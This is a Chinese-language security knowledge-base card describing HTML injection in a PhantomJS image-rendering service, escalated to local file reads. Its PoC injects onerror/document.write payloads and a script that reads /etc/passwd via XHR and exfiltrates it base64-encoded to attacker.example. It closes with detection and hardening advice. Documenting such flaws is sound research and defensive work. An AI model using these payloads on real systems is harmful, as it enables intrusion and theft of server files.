---
id: web-generic-xss-phantomjs-image-render-html-injection-file-read-exfil
title: PhantomJS 图片渲染服务参数 HTML 注入：onerror+document.write 绕过渲染竞态，在 file:// 上下文经 XHR 读本地文件（/etc/passwd 等）并 base64 外带
type: scenario
domain: web
path: web/generic/xss
technique: phantomjs-image-render-html-injection-xss-file-read-exfil
tags:
- web
- xss
- html-injection
- phantomjs
- headless-browser
- file-read
- ssrf
- image-rendering
- file-protocol
- xhr
- exfil
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1513
  verified_at: '2026-12-22T07:41:58+08:00'
  notes: 已对照原文全文与本地 8 张图逐张核对：header 参数 "> 闭合属性 HTML 注入、iframe 外链回显与 UA PhantomJS/2.1.1、onerror+document.write(test) 绕过截图竞态、window.location 显示 file:///var/task/[redacted].html、iframe 读同目录模板、外部脚本 XHR 读 file:// 后用 base64 经 /exfil?data= 外带、/etc/passwd 读取截图，均与原文一致；攻击者域名与作者名已用占位符匿名化，云厂商/Lambda 未入卡；dedup 仅自匹配，related 均非 PhantomJS 同链；无 affected_versions（原文无版本表述）。
url: /docs/web/generic/xss/web-generic-xss-phantomjs-image-render-html-injection-file-read-exfil/
draft: false
kb_aliases:
- PhantomJS 图片渲染 XSS
- 图片生成服务 HTML 注入
- PhantomJS file:// 本地文件读取
- 渲染竞态 document.write 绕过
- onerror document.write XSS
- PhantomJS XHR 读本地文件
- HTML 转图片 本地文件读取
---

## 一句话结论

把查询参数拼进 HTML 模板、再用 PhantomJS 无头浏览器渲染成图片供下载的服务，只要某个参数（如 `header`）未转义即可用 `">` 闭合属性做 HTML 注入 → 服务端 XSS；因页面是以 `file:///var/task/xxx.html` 这种本地文件加载的，执行中的 JS 可用 `iframe` 读同目录文件，并用外部脚本发 `XMLHttpRequest` 读 `file:///etc/passwd` 等本地任意文件，再把内容 `btoa` 后经 iframe 外带回攻击者服务器。PhantomJS 不等 JS 加载完就截图，直接写 `<script>`/`onerror` 常因竞态不执行，改用 `onerror="document.write(...)"` 可稳定触发。

## 原理

- **渲染管线与注入点**：下载接口形如 `GET /download?background=file.jpg&author=...&header=...&text=...&width=500&height=500`，参数被拼进 HTML 模板后由 PhantomJS 渲染成图片。`header` 落在 HTML 属性上下文中，提交 `header="><u>test` 即闭合属性并注入 `<u>` 标签（图片中显示带下划线的 test）；随后任意 HTML 元素（iframe、img、script 等）都会被 PhantomJS 的 WebKit 解析。
- **服务端 SSRF 与指纹**：注入 `<iframe src=https://attacker.example/ssrftest></iframe>` 后，生成的图片里出现攻击者服务器的 404 页面，证明 PhantomJS 在服务端渲染时加载了外部 URL；攻击者访问日志里的 UA 为 `Mozilla/5.0 (Unknown; Linux x86_64) AppleWebKit/538.1 (KHTML, like Gecko) PhantomJS/2.1.1 Safari/538.1`，确认渲染器是 PhantomJS 2.1.1。
- **PhantomJS 截图竞态**：普通 `<script>` 不执行、`<img src=x onerror=...>` 也多半不触发（作者试了约 50 种载荷才意识到；曾有一次在 100 次重定向尝试中才成功；重定向还会导致响应 `Internal server error`）。原因是 PhantomJS 不等页面 JS 完全加载/执行就渲染图片（作者此前写截图插件时也遇到同样问题）。
- **document.write 绕过竞态**：把 onerror 内容改成 `document.write('test')`，输出图片只剩 "test"，说明代码稳定执行了；原文作者未解释底层原因，只证实此写法有效。由此 `document.write(window.location)` 得到 `file:///var/task/<redacted>.html?...`，确认页面以本地文件形式加载（作者据此判断处于云函数类容器环境）。
- **file:// 上下文读文件**：同源下 `document.write('<iframe src=file:///var/task/<redacted>.html></iframe>')` 直接把同目录模板/源码渲染进图片 → `/var/task` 下文件可读。直接 `document.write('<iframe src=file:///etc/passwd></iframe>')` 不返回内容；改用外部脚本后，XHR 从 `file://` 上下文读取 `file:///etc/passwd` 成功（原文现象：PhantomJS 加载 `<iframe src="file://">` 时，XHR 完全可以访问 file:// 上下文，即读取任意本地文件）。
- **外部脚本与 base64 外带**：`document.write` 里写内联 JS 有坑，于是 `onerror="document.write('<script src=\"https://attacker.example/test.js\"></script>')"` 引入外部脚本；脚本里 `XMLHttpRequest` 读目标文件，`btoa(responseText)` 编码后 `document.write('<iframe src="https://attacker.example/exfil?data='+b64+'"></iframe>')` 让 PhantomJS 请求攻击者服务器，日志（如 `/exfil?data=PCFET0NUWVBFIGh0bWw+...`）解码即可拿到文件内容。

## 触发条件

- 应用有"参数→HTML 模板→渲染成图片/截图/PDF 并下载"的功能，用户参数拼进 HTML 且未做上下文转义（属性值可被 `">` 逃逸）。
- 渲染器为 PhantomJS（或类似的截图型无头浏览器），且存在"不等待 JS 完成即渲染"的竞态。
- PhantomJS 以 `file://` 打开页面（本地 HTML 模板/临时文件，而非 http URL），使其处于 file:// 上下文。
- 页面能加载外部脚本/发起外联（无 CSP 或网络出站限制），且攻击者有可接收外带请求的服务器。
- Web 进程对目标文件有读权限（如 `/etc/passwd`、`/var/task/` 下的应用源码）。

## 利用步骤

1. 找到生成图片的下载接口，查看所有参数（background/author/header/text/width/height 等）；对参数做 HTML 注入 fuzz：`header="><u>test` 输出图片出现标记 → 确认 HTML 注入。
2. 注入 `<iframe src="https://attacker.example/ssrftest"></iframe>`，确认图片中出现外部页面内容并从日志 UA 识别 PhantomJS/2.1.1（服务端 SSRF）。
3. 注入 `<img src=x onerror="document.write('test')">` 验证代码执行（图片仅剩 test）；再 `onerror="document.write(window.location)"` 得到 `file:///var/task/<redacted>.html?...`，确认执行上下文。
4. 读同目录文件：`onerror="document.write('<iframe src=file:///var/task/<redacted>.html></iframe>')"`，图片直接渲染出模板源码（可见 `{{header}}` 等占位符）。
5. 写外部脚本 `test.js`（XHR 读 `file://` 目标 → `btoa` → 用 iframe 请求攻击者 `/exfil?data=`），以 `onerror="document.write('<script src=\"https://attacker.example/test.js\"></script>')"` 引入。
6. 在攻击者访问日志里取 `data=` 的 base64 解码得到文件内容；把脚本里的目标路径换成 `/etc/passwd` 再打一次，成功读取系统文件（原文截图展示了 passwd 内容）。

## PoC

注入与执行上下文确认（依次）：

```text
GET /download?background=file.jpg&author=user&header="><u>test&text=&width=500&height=500 HTTP/1.1
Host: target
```

```text
header=<iframe src=https://attacker.example/ssrftest></iframe>
```

```text
header=<img src="x" onerror="document.write('test')" />
header=<img src="x" onerror="document.write(window.location)" />
# 输出图片显示：file:///var/task/<redacted>.html?...&author=...&background=http%3A%2F%2F...&width=...
```

读同目录文件：

```text
header=<img src="xasdasdasd" onerror="document.write('<iframe src=file:///var/task/<redacted>.html></iframe>')"/>
```

加载外部脚本：

```text
header=<img src="xasdasdasd" onerror="document.write('<script src="https://attacker.example/test.js"></script>')"/>
```

test.js：

```js
function reqListener () {
    var b64 = btoa(this.responseText);
    document.write('<iframe src="https://attacker.example/exfil?data=' + b64 + '"></iframe>');
}
var oReq = new XMLHttpRequest();
oReq.addEventListener("load", reqListener);
oReq.open("GET", "file:///etc/passwd");
oReq.send();
```

攻击者访问日志（形态）：

```text
"GET /exfil?data=PCFET0NUWVBFIGh0bWw+CjxodG1sPg... HTTP/1.1" 404 548 "-" "Mozilla/5.0 (Unknown; Linux x86_64) AppleWebKit/538.1 (KHTML, like Gecko) PhantomJS/2.1.1 Safari/538.1"
```

## 变体与关联

- 关联：[[web-generic-xss-wkhtmltopdf-local-file-read-shadow-login]]（wkhtmltopdf 渲染 HTML→PDF 时在 file:// 上下文用 XHR 读 /etc/passwd、/etc/shadow）。
- 关联：[[web-generic-xss-pdf-renderer-option-injection-enable-local-file-access]]（PDF 渲染器需先注入 `--enable-local-file-access` 才能 file:// XHR；本卡 PhantomJS 场景可直接读）。
- 关联：[[web-generic-ssrf-url-fetch-render-remote-svg-xss-file-read]]、[[web-generic-ssrf-wkhtmltopdf-iframe-302-redirect-file-protocol-local-file-read]]（其他渲染/转换类服务的 SSRF 与本地文件读）。
- 变体：只要渲染器也是"不等待 JS 完成即截图"（旧版 headless 框架），可复用 `onerror+document.write` 绕过竞态；只能读同目录文件时，先读模板/源码（如 `index.js`）扩展信息。
- 边界：页面若以 http(s) 加载而非 file://、有 CSP 禁止外联、或 PhantomJS 禁用本地文件访问时，本地文件读取不成立；原文未解释 `document.write` 绕过竞态的原理。

## 检测与防御

- 对拼接进 HTML 的所有用户参数做上下文相关转义（属性值至少转义 `"` `'` `<` `>`），或用模板引擎自动转义、禁用原始 HTML 拼接。
- 渲染服务最小权限运行，网络出站白名单（禁止访问内网和任意外部域名）；尽量以 http(s) 本地服务承载页面而不是 file://，让同源策略生效；升级/替换已停止维护的 PhantomJS。
- 检测：生成图片的请求参数出现 `onerror=`、`document.write`、`<iframe`、`<script`、`file://` 等特征；渲染器出站请求中出现攻击者域名的 `/exfil?data=<长 base64>`；渲染进程读取 `/etc/passwd`、应用源码等非业务文件。
- 加固：对渲染结果只返回图片、不执行用户提供的 HTML；限制渲染进程文件系统只读范围。
